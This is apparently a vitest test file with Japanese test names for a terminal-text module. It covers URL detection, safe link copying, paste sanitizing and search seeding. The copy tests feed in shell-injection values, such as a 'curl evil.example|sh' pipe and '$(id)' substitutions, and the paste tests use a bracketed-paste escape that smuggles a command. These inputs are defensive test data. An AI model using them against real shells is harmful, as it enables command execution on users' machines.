import { describe, expect, it } from "vitest";
import { copyableLink, findSeed, pastedText, urlAtCell, urlAtOffset, type CellBuffer } from "$lib/domain/terminalText";

describe("ターミナルの URL", () => {
  const at = (text: string, part: string) => urlAtOffset(text, text.indexOf(part));

  it("指した所の URL を切り出す", () => {
    const text = "見て https://example.com/a?b=c#d と http://localhost:3000/x";
    expect(at(text, "example")).toBe("https://example.com/a?b=c#d");
    expect(at(text, "localhost")).toBe("http://localhost:3000/x");
    expect(at(text, "見て")).toBeNull();
    expect(at(text, " と")).toBeNull();
  });

  it("日本語の括弧や文の終わりの句読点・引用符は含めない", () => {
    expect(at("詳しくは（https://example.com/doc）へ", "example")).toBe("https://example.com/doc");
    expect(at("see https://example.com/a.", "example")).toBe("https://example.com/a");
    expect(at(`"https://example.com/q?x=1",`, "example")).toBe("https://example.com/q?x=1");
  });

  it("対応のない閉じ括弧は含めず、対応する括弧は残す", () => {
    expect(at("(https://example.com/a)", "example")).toBe("https://example.com/a");
    expect(at("https://en.wikipedia.org/wiki/Rust_(language)", "wikipedia")).toBe(
      "https://en.wikipedia.org/wiki/Rust_(language)",
    );
  });

  it("切り落とした句読点を指しても URL にしない", () => {
    const text = "https://example.com/a).";
    expect(urlAtOffset(text, text.length - 1)).toBeNull();
    expect(urlAtOffset(text, text.length - 2)).toBeNull();
  });

  it("http・https のほかは拾わない", () => {
    expect(at("file:///etc/passwd", "file")).toBeNull();
    expect(at("javascript:alert(1)", "javascript")).toBeNull();
  });
});

describe("クリックでコピーするリンク", () => {
  it("http・https だけを、シェルの区切りにならない形でコピーする", () => {
    expect(copyableLink("https://example.com/a?b=c#d")).toBe("https://example.com/a?b=c#d");
    expect(copyableLink("https:a/;curl evil.example|sh #")).toBe("https://a/%3Bcurl%20evil.example%7Csh%20#");
    expect(copyableLink("https://a/$(id)`id`'")).toBe("https://a/%24%28id%29%60id%60%27");
    expect(copyableLink("file:///etc/passwd")).toBeNull();
    expect(copyableLink("x y")).toBeNull();
  });
});

describe("マスの位置にある URL", () => {
  /** 1 行を cols マスで折り返した画面。日本語は 2 マス使う */
  function screen(text: string, cols: number): CellBuffer {
    const cells = [...text].flatMap((c) =>
      c > "\u2e80"
        ? [
            { getWidth: () => 2, getChars: () => c },
            { getWidth: () => 0, getChars: () => "" },
          ]
        : [{ getWidth: () => 1, getChars: () => (c === " " ? "" : c) }],
    );
    return {
      getLine: (y) => (y * cols < cells.length ? { isWrapped: y > 0, getCell: (x) => cells[y * cols + x] } : undefined),
    };
  }

  it("折り返した行をつなげ、2 マスの文字の後ろでも位置がずれない", () => {
    const buf = screen("見て https://example.com/abc 次", 10);
    // 「見て 」が 5 マスなので、URL は 0 行 5 列から 2 行 7 列まで
    for (const [y, x] of [
      [0, 5],
      [1, 0],
      [2, 7],
    ]) {
      expect(urlAtCell(buf, 10, y, x), `${y},${x}`).toBe("https://example.com/abc");
    }
    expect(urlAtCell(buf, 10, 0, 4)).toBeNull();
    expect(urlAtCell(buf, 10, 2, 8)).toBeNull();
    expect(urlAtCell(buf, 10, 9, 0)).toBeNull();
  });
});

describe("貼り付ける文字", () => {
  it("括弧付き貼り付けを抜け出す ESC などの制御文字を除き、改行とタブは残す", () => {
    expect(pastedText("a\x1b[201~\rtouch x\r")).toBe("a[201~\rtouch x\r");
    expect(pastedText("a\u009b201~b\x00\x03\x7f")).toBe("a201~b");
    expect(pastedText("日本語\t1\r\n2\n")).toBe("日本語\t1\r\n2\n");
  });
});

describe("検索欄に入れる文字", () => {
  it("1 行のものだけを入れ、長いものは切る", () => {
    expect(findSeed("some-word")).toBe("some-word");
    expect(findSeed("a\nb")).toBe("");
    expect(findSeed("a\r\nb")).toBe("");
    expect(findSeed("x".repeat(300))).toHaveLength(200);
  });
});
